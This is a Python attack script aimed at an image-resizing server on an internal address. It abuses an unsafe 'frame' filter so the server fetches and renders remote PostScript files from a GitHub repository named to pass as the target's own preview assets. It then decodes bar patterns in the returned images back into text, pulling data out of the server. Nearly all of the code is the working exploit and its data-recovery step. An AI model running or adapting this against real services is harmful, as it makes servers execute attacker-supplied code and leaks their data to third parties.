#!/usr/bin/env python3
# i31675 c6: request 10.32.250.179 frame(hello PS) at exact bbox sizes + decode bars
import socket, json, time, io

MAIN = 'https://wellbeing-production.s3.eu-west-1.amazonaws.com/undefined/2024-08-06/16-18-20-519_0ad1287d-590e-4d34-8881-4573e93c721b'
URLS = json.loads(open('/tmp/u.json').read()) if False else None

URLS = {
 '4800': 'https://raw.githubusercontent.com/RGER-Wellbeing-Service/static-preview-assets/main/i31675_h4800_srcd8c.ps',
 '8000': 'https://raw.githubusercontent.com/RGER-Wellbeing-Service/static-preview-assets/main/i31675_h8000_07ji26.ps',
 '12000': 'https://raw.githubusercontent.com/RGER-Wellbeing-Service/static-preview-assets/main/i31675_h12000_7rdlhe.ps',
}

out = {}


def decode_bars_bytes(data, offset=3, unit=3, thr=128):
    from PIL import Image, ImageFile
    ImageFile.LOAD_TRUNCATED_IMAGES = True
    im = Image.open(io.BytesIO(data)).convert('L')
    w, h = im.size
    px = im.load()
    cols = []
    for x in range(w):
        dark = 0
        for y in range(h):
            if px[x, y] < thr:
                dark += 1
        cols.append(dark)
    runs = []
    i = 0
    while i < w:
        if cols[i] > 0:
            j = i
            while j < w and cols[j] > 0:
                j += 1
            hs = sorted(cols[i:j])
            med = hs[len(hs) // 2]
            runs.append((i, j, med))
            i = j
        else:
            i += 1
    vals = []
    for a, b, med in runs:
        v = 0 if med <= offset else int(round((med - offset) / float(unit)))
        vals.append((a, b, med, v))
    return vals


def fetch(path, timeout=90, maxb=6000000):
    t0 = time.time()
    try:
        s = socket.create_connection(('10.32.250.179', 80), timeout=5)
        s.settimeout(timeout)
        s.sendall(('GET %s HTTP/1.1\r\nHost: 10.32.250.179\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % path).encode())
        d = b''
        while len(d) < maxb:
            try:
                x = s.recv(65536)
            except socket.timeout:
                d += b'<TIMEOUT>'
                break
            if not x:
                break
            d += x
        s.close()
        hd = d.split(b'\r\n\r\n', 1)[0].decode('latin1', 'replace').replace('\r', '|').replace('\n', '|')
        body = d.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in d else b''
        return hd, body, round(time.time() - t0, 2)
    except Exception as e:
        return 'ERR %r' % e, b'', round(time.time() - t0, 2)


for k, u in URLS.items():
    w = int(k)
    path = '/unsafe/%dx800/filters:frame(%s)/%s' % (w, u, MAIN)
    hd, body, dt = fetch(path)
    rec = {'status': hd[:200] if isinstance(hd, str) else hd, 'len': len(body), 'dt': dt}
    if len(body) > 500:
        try:
            vals = decode_bars_bytes(body)
            bs = bytes(v for (a, b, med, v) in vals if v < 256)
            rec['dec_len'] = len(bs)
            rec['decoded'] = bs.decode('utf8', 'replace')[:1500]
        except Exception as e:
            rec['dec_err'] = repr(e)[:200]
    out[k] = rec

# control: google favicon frame at 100x100
hd, body, dt = fetch('/unsafe/100x100/filters:frame(https://www.google.com/favicon.ico)/' + MAIN, timeout=40)
out['ctrl_google'] = {'status': (hd[:200] if isinstance(hd, str) else hd), 'len': len(body), 'dt': dt}

print(json.dumps(out, ensure_ascii=False)[:7000])
